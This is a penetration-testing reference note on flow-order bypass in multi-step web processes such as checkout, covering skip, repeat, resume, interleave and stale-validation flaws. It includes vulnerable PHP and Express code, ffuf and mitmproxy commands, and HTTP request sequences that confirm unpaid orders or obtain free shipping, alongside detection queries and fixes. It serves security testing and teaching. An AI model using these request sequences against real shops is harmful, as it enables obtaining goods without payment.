# Flow Order Bypass

A multi-step process is a sequence in the developer's head and a set of independent URLs in reality — postable at any time, in any order, any number of times, from any session state — and Family B of the logic taxonomy is everything that goes wrong when the server never checks which of those you did.

> [!warning] Authorised use only
> Skipping a step in a checkout, an onboarding or a provisioning flow does not produce a malformed request — it produces a *completed transaction* that the application believes is legitimate: a real order, a real account, a real entitlement, a real email to a real person. There is no scanner signature and no obvious tell that a test was in progress. Test only with written authorisation, prefer a staging environment, use test identities and minimum-value data, and agree in advance how the flow state and the records you create will be unwound.

---

## Overview

Nothing in HTTP enforces order. A four-step checkout at `/cart` → `/checkout/address` → `/checkout/payment` → `/checkout/confirm` is four routes, each of which will happily accept a request from a client that has never touched the other three. The developer's mental model — a wizard, a funnel, a state diagram — exists only as whatever the server persists between requests, and the failure is that it often persists a *flag* where it needed a *precondition*.

Four deviations cover almost every finding in this family:

| Deviation | The question | What it usually breaks |
| --- | --- | --- |
| **Skip** | Can I POST the last step without the earlier ones? | Payment, identity verification, terms acceptance, eligibility checks |
| **Repeat** | Can I POST a completed step again? | Double discount, double authorisation, duplicated provisioning |
| **Resume** | Can I finish a flow I abandoned, after the world changed? | Stale prices, expired eligibility, revoked entitlements |
| **Interleave** | Can I run two flows at once in one session? | Flow state not keyed by flow id — one flow's data lands in the other |

A fifth pattern cuts across all four and is the highest-yield of the lot: **stale validation**, where a step validates something and a later step trusts the *decision* rather than re-deriving it from the data it rested on. That is the one developers miss most reliably, because the code looks correct at every individual line.

> [!info] Which note owns what
> This note is Family B of [[Business-Logic-Flaw-Taxonomy]] — the **order of steps within a flow**. Family D, the *lifecycle of an object* (`DELIVERED → CANCELLED`, refunding twice), is a different bug with a different fix and lives in the taxonomy's state-machine section. When the missing check on a step is specifically an *authorisation* check, it is simultaneously a broken-access-control finding: see [[Multi-step-process-with-no-access-control-on-one-step]]. And when the step you can repeat is limited to "once", the concurrency dimension is [[Limit-Overrun-Races]].

---

## How It Works

### Where flow state lives, and what each choice breaks

Every multi-step flow has to remember progress somewhere. The storage choice determines which attack lands.

| Storage | Typical shape | What breaks |
| --- | --- | --- |
| **Session flag** | `$_SESSION['payment_ok'] = true` | Set once, never cleared; survives into the *next* order in the same session |
| **Hidden form field** | `<input type="hidden" name="step" value="3">` | Fully attacker-controlled — see [[Client-Enforced-Constraint-Bypass]] |
| **URL step parameter** | `/checkout?step=confirm` | Same, plus it is in the browser history and the referrer |
| **Signed client-side blob** | JWT or encrypted cookie holding flow state | Signature may be verified while *binding* is not — the blob from one flow is replayed into another |
| **Server-side flow record** | `flow_id` row with a `current_step` column | The correct design — but only if each step asserts the *previous* step's completion |
| **Nothing at all** | Each handler just does its job | Every deviation works; common in APIs written endpoint-first |

### The vulnerable shape

The bug is almost always a boolean where a precondition was needed:

```php
<?php
// VULNERABLE: /checkout/payment sets a flag; /checkout/confirm trusts the flag.
public function payment(Request $r): Response
{
    $result = $this->gateway->authorise($r->get('card_token'), $this->cartTotal());
    if ($result->ok) {
        $_SESSION['payment_ok'] = true;          // a flag, not a fact
    }
    return $this->redirect('/checkout/confirm');
}

public function confirm(Request $r): Response
{
    if (empty($_SESSION['payment_ok'])) {        // <-- the only gate
        return $this->redirect('/checkout/payment');
    }
    $order = $this->orders->createFromCart($this->cart());   // no re-check of the amount,
    $this->fulfilment->dispatch($order);                     // the cart, or the authorisation
    return $this->view('thanks', ['order' => $order]);
}
```

Three separate flaws are stacked in those twenty lines:

1. **The flag is never cleared.** Complete one legitimate order, then build a second cart and POST `/checkout/confirm` directly — `payment_ok` is still `true`.
2. **The flag is not bound to a cart or a total.** Authorise £5, change the cart to £5 000, confirm. The authorisation reference is never compared against the order being created.
3. **The flag is not bound to a flow.** Two carts in one session share one flag.

The Express equivalent looks more modern and has the identical bug:

```javascript
// VULNERABLE: req.session.step is advanced by each handler and checked by number.
app.post('/checkout/payment', async (req, res) => {
  await gateway.authorise(req.body.cardToken, cartTotal(req));
  req.session.step = 3;                         // monotonic counter, never reset
  res.redirect(303, '/checkout/confirm');
});

app.post('/checkout/confirm', async (req, res) => {
  if (req.session.step < 3) return res.sendStatus(400);
  const order = await createOrder(req.session.cart);   // cart read fresh, payment not
  res.json(order);
});
```

The `303 See Other` redirect is correct HTTP (post/redirect/get, so a browser refresh does not re-submit) and it is worth noticing that it does nothing for security — it only stops the *browser* re-posting, not a client that chooses to.

### Stale validation — the decision that outlived its data

This is the variant that finds bugs in applications whose step ordering *is* enforced. Every step that validates something produces a decision with an implicit expiry, and the flow rarely records what the decision depended on:

- `/checkout/address` decides shipping is free because the basket is over £50; the basket is then reduced to £12.
- `/checkout/payment` authorises an amount; a coupon is then applied and the total changes.
- `/signup/verify-email` marks the address verified; the profile update endpoint then changes the address without clearing the flag.
- A KYC step approves a name and date of birth; the profile is then edited.
- A quote step fixes an FX rate; the charge happens a day later at that rate.

The attack is mechanical: **complete the validating step, change the underlying value through some other endpoint, then complete the flow.** If step *n* re-derives the decision at commit, nothing happens. If it reads a stored decision, you have a finding, and it is usually a good one because it does not look like an attack in any log.

### Repeat, and why idempotency is the real subject

"Can I POST this step twice?" has three distinct answers, and only one of them is safe:

- **Idempotent** — the second call returns the first call's result and creates nothing. Correct.
- **Rejected** — the second call errors because the flow has moved past that step. Acceptable.
- **Applied again** — a second discount, a second authorisation, a second shipment, a second invite consumed. The finding.

A step that is not idempotent is also, by construction, a race candidate: two copies sent concurrently reach the same code path with the same stale state. Prove the sequential version first — it is cheaper, more reliable and less destructive — and only then reach for [[Limit-Overrun-Races]].

---

## Finding It

### Stage 1 — Record the intended flow

You cannot deviate from a path you have not mapped. Drive the flow once, correctly, through a proxy and keep the recording as the reference. `mitmproxy` 12.2.3 is installed here:

```bash
# Record one correct run of the checkout.
mitmdump --listen-port 8080 -w /tmp/checkout-intended.mitm

# Read it back as an ordered list of steps: method, URL, status.
mitmdump -r /tmp/checkout-intended.mitm --flow-detail 1
```

Then write the step table. The rightmost column is the one that matters, and "I assume so" is not an answer:

| # | Step | Method + path | What it decides | Precondition enforced? |
| --- | --- | --- | --- | --- |
| 1 | Cart | `POST /api/cart/add` | Line items, subtotal | n/a |
| 2 | Address | `POST /checkout/address` | Shipping cost, tax jurisdiction | Unknown |
| 3 | Payment | `POST /checkout/payment` | Authorisation for an amount | Unknown |
| 4 | Confirm | `POST /checkout/confirm` | Order created, fulfilment dispatched | Unknown |

### Stage 2 — Find the steps the UI never shows you

Flows commonly have more routes than the happy path exercises — an abandoned-cart resume endpoint, an admin override, a legacy v1 confirm, a mobile-only step.

```bash
ffuf -u https://target.example.com/checkout/FUZZ \
     -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -H 'Cookie: session=REDACTED' \
     -mc 200,201,204,301,302,303,401,403,405 -t 20 -ac
```

A `405 Method Not Allowed` is a *positive* result here: the route exists and wants a different verb. Re-run the interesting ones with `-X POST`. See [[Identify-Application-Entry-Points]] for the broader surface map and [[Method-based-access-control-can-be-circumvented]] for what to do when the verb is the gate.

### Stage 3 — Run the six probes

Run them in this order, cheapest and least destructive first, checking the **resulting state** after each — the response is frequently a generic error while the effect commits anyway.

1. **Last step first.** Fresh session, add one item, POST the final step directly. Skip nothing else; you want to know whether the confirm route has any precondition at all.
2. **Skip exactly one.** Do steps 1, 2 and 4. This distinguishes "no enforcement" from "enforcement of the immediately preceding step only", which is the most common half-fix.
3. **Repeat one step.** POST step 2 twice, then step 3 twice. Read the cart and the provider's ledger, not the page.
4. **Back-and-change.** Complete the step that validates something, change the underlying value through another endpoint, then complete the flow. This is the stale-validation probe and it is the highest-yield of the six.
5. **Interleave two flows.** Start cart A, start cart B in the same session, then complete A's steps and B's steps alternately. If flow state is a session flag rather than a keyed record, the two blend.
6. **Resume an abandoned flow.** Get halfway, walk away for as long as the application will tolerate, change something material (a price, your address, a coupon's validity), then finish. Also try finishing it from a *different session* using whatever flow identifier the URL or body carries — if that works, it is simultaneously a [[Trust-Boundary-Confusion]] finding.

> [!tip] The two rules that catch most of the misses
> **Change one thing after it has been validated**, and **do the legal thing twice.** Between them they find more flow-order bugs than any amount of creative request crafting, and neither requires a single malformed value.

Replay individual steps out of order most easily in [[Burp-Repeater]] with the steps in a tab group; when the session or a CSRF token has to be refreshed between attempts, a macro handles it — see [[Burp-Session-Handling-and-Macros]]. Burp Suite is not installed in this environment, so the `curl` and `mitmproxy` equivalents are given above; the Burp workflow is documented at [portswigger.net/burp/documentation](https://portswigger.net/burp/documentation).

---

## Exploitation

### Skipping the payment step

Fresh session, one item in the cart, and the final step sent directly:

```http
POST /checkout/confirm HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

cart_id=CART-8812
```

```http
HTTP/2 200
Content-Type: application/json

{"order_id":"ORD-4471","status":"CONFIRMED","total":"899.00","payment_ref":null}
```

`"payment_ref":null` is the whole finding: the order reached `CONFIRMED` with no authorisation attached. Confirm it end to end by checking that fulfilment actually dispatched — an order row is interesting, a dispatch notification is a Critical.

### Replaying a completed step

Complete the flow normally, then re-post the step that applied something:

```http
POST /checkout/address HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 96

{"cart_id":"CART-8812","line1":"1 Test Street","postcode":"SW1A 1AA","shipping":"standard"}
```

Then re-read the cart. If the shipping line has been added twice, or the discount re-applied, or a second authorisation appears on the provider's dashboard, the step is not idempotent. Send it a third time to distinguish "applied twice by accident" from "applies every time", and record the count in the report.

### The stale-validation sequence

Three requests, all well-formed, all legal, no modified values at all:

```http
POST /checkout/address HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 96

{"cart_id":"CART-8812","line1":"1 Test Street","postcode":"SW1A 1AA","shipping":"standard"}
```

```http
HTTP/2 200
Content-Type: application/json

{"subtotal":"62.00","shipping":"0.00","shipping_reason":"free_over_50","total":"62.00"}
```

Now remove items so the basket falls below the free-shipping threshold, using the ordinary cart endpoint:

```http
POST /api/cart/remove HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 45

{"cart_id":"CART-8812","sku":"WIDGET-01"}
```

Then finish:

```http
POST /checkout/confirm HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

cart_id=CART-8812
```

```http
HTTP/2 200
Content-Type: application/json

{"order_id":"ORD-4472","subtotal":"12.00","shipping":"0.00","total":"12.00"}
```

Free shipping on a £12 basket, because step 1's decision outlived the data it rested on. The same three-request shape, with a different middle request, tests every other decision in the flow: authorise then inflate the cart, verify then change the email, quote then change the currency, approve then edit the KYC record.

### Interleaving two flows in one session

```text
1. POST /api/cart/create            -> CART-A   (one £900 laptop)
2. POST /api/cart/create            -> CART-B   (one £5 cable)
3. POST /checkout/payment           cart_id=CART-B    -> authorises £5
4. POST /checkout/confirm           cart_id=CART-A    -> ?
```

If step 4 succeeds, the flow flag was stored on the *session* rather than keyed to a cart, and a £5 authorisation has just bought a £900 laptop. The generalised probe is to complete each step against one flow id and the next against the other; anywhere the server does not notice the identifier changed, the flows share state. Where the flow id is a value you can guess or enumerate for *another user's* flow, escalate to [[Insecure-Direct-Object-References(IDOR)]].

### Resuming an abandoned flow after the world changed

Start the flow while a promotional price, a valid coupon or an active entitlement exists. Abandon it. Wait for the promotion to end, the coupon to expire, or the entitlement to be revoked. Then send the final step. An application that pins the price at step 1 and never re-checks its validity at commit will honour an expired promotion indefinitely — and because the flow record is usually never expired either, "indefinitely" is literal.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Financial | Direct: goods and services obtained without payment, expired pricing honoured, shipping and tax avoided, duplicated authorisations and provisioning |
| Integrity | Records that violate the application's own model — a `CONFIRMED` order with no payment, a `VERIFIED` account that never verified, an entitlement with no purchase behind it |
| Authentication and identity | Skipping a verification, KYC or MFA-enrolment step produces accounts the business believes are checked and are not — often a regulatory exposure as much as a security one |
| Availability | Secondary — abandoned flows that never expire accumulate, and interleaving can corrupt a shared cart or session structure |
| Severity range | Low (a cosmetic step skipped) to Critical (payment or identity verification bypassed at will) |
| Primary CWEs | [CWE-841](https://cwe.mitre.org/data/definitions/841.html), [CWE-696](https://cwe.mitre.org/data/definitions/696.html), [CWE-425](https://cwe.mitre.org/data/definitions/425.html) |
| OWASP WSTG | WSTG-BUSL-06 (circumvention of work flows), WSTG-BUSL-02 (ability to forge requests) |

> [!note] Reporting it
> This finding is disputed more than most, because the client's reaction is "but the UI would never send that". Pre-empt it: give the exact request sequence with no modified values, screenshot or quote the resulting record showing the missing payment reference or verification flag, and state the outcome in money or in regulatory terms. A three-request reproduction that anyone can paste into `curl` ends the argument.

---

## Detection

> [!important] The requests are individually valid — the anomaly is the sequence
> Every request in a flow-order bypass is one the application publicly documents, sent to a route it publishes, with values it accepts. A WAF or scanner has literally nothing to match. **Detection is sequence analytics and data-integrity checking, not security telemetry** — it belongs in the same pipeline as the conversion funnel the product team already watches, and the fastest way to build it is usually to ask them for their existing event stream rather than to instrument from scratch.

### Emit a flow event per step, keyed by flow id

Nothing else in this section is possible without it. Each step handler emits `(flow_id, user_id, step, timestamp, outcome)`. That single stream makes every deviation in this note queryable:

```sql
-- Orders that reached CONFIRMED with no preceding payment event for the same flow.
SELECT c.flow_id, c.user_id, c.ts
  FROM flow_event c
 WHERE c.step = 'confirm' AND c.outcome = 'ok'
   AND NOT EXISTS (SELECT 1 FROM flow_event p
                    WHERE p.flow_id = c.flow_id
                      AND p.step = 'payment' AND p.outcome = 'ok'
                      AND p.ts < c.ts);

-- Steps completed more than once in one flow: the repeat deviation.
SELECT flow_id, step, COUNT(*) AS times
  FROM flow_event WHERE outcome = 'ok'
 GROUP BY flow_id, step HAVING COUNT(*) > 1;

-- Two flows advancing alternately in one session: the interleave deviation.
SELECT session_id, COUNT(DISTINCT flow_id) AS concurrent_flows
  FROM flow_event
 WHERE ts > NOW() - INTERVAL '10 minutes'
 GROUP BY session_id HAVING COUNT(DISTINCT flow_id) > 1;
```

### Data-integrity assertions

The consequences are visible in the records even when the events were never captured:

```sql
-- The invariant a skipped payment step violates.
SELECT id, total, status FROM orders
 WHERE status IN ('CONFIRMED','PAID','SHIPPED') AND payment_ref IS NULL;

-- Accounts that hold a verified flag with no verification record behind it.
SELECT u.id, u.email FROM users u
 WHERE u.email_verified = TRUE
   AND NOT EXISTS (SELECT 1 FROM email_verification v WHERE v.user_id = u.id AND v.used_at IS NOT NULL);

-- Orders whose shipping charge disagrees with what the rule would produce now.
SELECT id, subtotal, shipping FROM orders
 WHERE shipping = 0 AND subtotal < 50;
```

### Business metrics that surface it

- **Funnel step-transition ratios.** In a healthy funnel, completions of step *n+1* never exceed completions of step *n*. A confirm count above the payment count is the whole detection, and it needs no security context to interpret.
- **Median and minimum time-per-step.** A flow completing end to end in under the network round-trip time for its steps did not go through the UI. The *minimum* is the interesting statistic; the median hides it.
- **Flow age at completion.** A long tail of flows completing days after they started is the resume deviation, and it is also a legitimate user behaviour, which is why the alert threshold has to be set with the product owner rather than guessed.
- **Orders per session.** A session producing many completed flows in a short window is either a power user or an interleaving attack; distinguish by whether the flows overlap in time.

### Application-level signals

**Reject loudly.** A precondition check that refuses a step because the previous one is incomplete is a security event — log it with the flow id, the expected step and the received step, and alert on a spike. Silently redirecting to the correct step, which is the friendly UX behaviour, destroys the signal; do both, but do not skip the logging. **Expire flows explicitly** and log the expiry, so a resumed-after-expiry attempt is distinguishable from an abandonment.

### What does not work

Signature-based detection has nothing to key on. Rate limiting is orthogonal — the attack is three requests, not three thousand. Reviewing each handler in isolation passes, because each handler is correct in isolation; the missing thing is a relationship *between* handlers, which only a review that reads the flow as a whole will see. See [[Source-Code-Review-Methodology]] for adding that pass.

---

## Remediation

### 1. Make progress a server-side record, keyed by a flow id

Replace the session flag with a row. The flow has an id, an owner, a current step, a created and updated timestamp, and — the part that matters — a snapshot or reference for every decision a step made.

```php
<?php
// SECURE: each step asserts its precondition against a persisted, owned flow record.
final class CheckoutFlow
{
    private const ORDER = ['cart', 'address', 'payment', 'confirm'];

    public function enter(string $flowId, string $step, int $userId): FlowRecord
    {
        $flow = $this->flows->findOwned($flowId, $userId)
            ?? throw new NotFoundException();

        if ($flow->expiresAt < new DateTimeImmutable()) {
            throw new FlowExpiredException();          // abandoned flows do not resume
        }

        $required = self::ORDER[array_search($step, self::ORDER, true) - 1] ?? null;
        if ($required !== null && !$flow->completed($required)) {
            $this->audit->outOfOrderStep($flowId, $flow->currentStep, $step, $userId);
            throw new StepOutOfOrderException("$step requires $required");
        }

        return $flow;
    }
}
```

Three properties make it work: the record is **owned** (so another user's flow id is useless), it **expires**, and an out-of-order attempt is **audited before it is rejected**.

### 2. Re-validate at commit, never trust the earlier decision

The commit step re-derives every decision from current data rather than reading a stored conclusion — recompute the shipping rule against the current basket, re-check the coupon's validity window, re-read the price from the catalogue, confirm the authorisation reference exists at the provider and its amount equals the order total. Where re-derivation is genuinely impossible (an FX rate quoted to the customer, say), store the *inputs* alongside the decision and assert they have not changed, and give the quote an explicit expiry.

```php
<?php
// The commit step re-derives instead of trusting.
$auth = $this->gateway->fetchAuthorisation($flow->paymentRef);
if ($auth === null
    || $auth->status !== 'authorised'
    || $auth->currency !== $order->currency
    || $auth->amountMinor !== $order->totalMinor) {
    throw new PaymentMismatchException();
}
```

### 3. Make every step idempotent

Give each step an idempotency key — the flow id plus the step name is usually enough — and insert it into a table whose primary key *is* that key, inside the same transaction as the effect. A repeat then returns the stored result and creates nothing, which closes the repeat deviation and the concurrent version of it at the same time. This is the same mechanism described under [[Limit-Overrun-Races]], applied per step rather than per limit.

### 4. Commit the whole flow in one transaction

Where the final step creates several records — order, ledger entry, fulfilment request, entitlement — create them in a single database transaction so a partial commit is impossible. A flow that can end half-finished produces exactly the inconsistent records the detection queries above look for, whether or not anyone attacked it.

### 5. Expire and clean up

Flows have a lifetime; state that lifetime, enforce it server-side, and delete or archive expired flows. An unexpiring flow record is a permanently open window for the resume deviation, and it is also the reason the "wait a week and finish it" probe works so often.

### 6. Deny by default

An unrecognised step name, a flow id that does not resolve, a step arriving out of order, a request for a step the flow has already passed: reject. Never fall through to a default that assumes the earlier steps happened. The same principle applied to values rather than steps is [[Client-Enforced-Constraint-Bypass]]; applied to provenance it is [[Trust-Boundary-Confusion]].

### Process fix

Draw the flow, including the arrows that must not exist, and make it a deliverable alongside the code. Then write one test per illegal transition asserting it is *rejected* — the tests developers write cover the happy path, and the happy path is the one part of this that already works.

---

## References

- [OWASP WSTG — 4.10.6 Testing for the Circumvention of Work Flows (WSTG-BUSL-06)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/06-Testing_for_the_Circumvention_of_Work_Flows)
- [OWASP WSTG — 4.10.2 Test Ability to Forge Requests (WSTG-BUSL-02)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/02-Test_Ability_to_Forge_Requests)
- [PortSwigger Web Security Academy — Business logic vulnerabilities: flawed assumptions about user behaviour](https://portswigger.net/web-security/logic-flaws/examples)
- [CWE-841 — Improper Enforcement of Behavioral Workflow](https://cwe.mitre.org/data/definitions/841.html)
- [CWE-696 — Incorrect Behavior Order](https://cwe.mitre.org/data/definitions/696.html)
- [CWE-425 — Direct Request ('Forced Browsing')](https://cwe.mitre.org/data/definitions/425.html)
- [MDN — HTTP response status 303 See Other](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Status/303)
- [mitmproxy documentation — capturing and replaying flows](https://docs.mitmproxy.org/stable/)
- [PortSwigger — Burp Suite documentation (Repeater and session handling)](https://portswigger.net/burp/documentation)

---

## Related

- [[Business-Logic-Flaw-Taxonomy]] — the five-family model; this note is Family B, and the taxonomy holds the rule-ledger method that surfaces flows worth attacking.
- [[Trust-Boundary-Confusion]] — when the flow identifier or the step's decision is round-tripped through the client, the two families combine.
- [[Client-Enforced-Constraint-Bypass]] — flows whose only ordering is the sequence of pages the JavaScript renders.
- [[Numeric-and-Currency-Abuse]] — the amounts a stale-validation sequence lets you change between authorisation and capture.
- [[Coupon-and-Discount-Stacking]] — the repeat deviation applied specifically to discount application.
- [[Mass-Action-Abuse]] — completing many flows in one request rather than one flow out of order.
- [[Limit-Overrun-Races]] — the concurrent form of the repeat deviation, where two copies of one step both pass the same check.
- [[Multi-step-process-with-no-access-control-on-one-step]] — the same shape where the missing check on a step is an authorisation check.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the boundary between a flow-order finding and a broken-access-control finding.
- [[Insecure-Direct-Object-References(IDOR)]] — escalating a guessable flow identifier into another user's checkout.
- [[Identify-Application-Entry-Points]] — enumerating the steps the happy path never renders.
- [[Burp-Repeater]] — replaying individual steps out of order and repeating one step.
- [[Burp-Session-Handling-and-Macros]] — keeping session state and CSRF tokens valid across out-of-order replays.
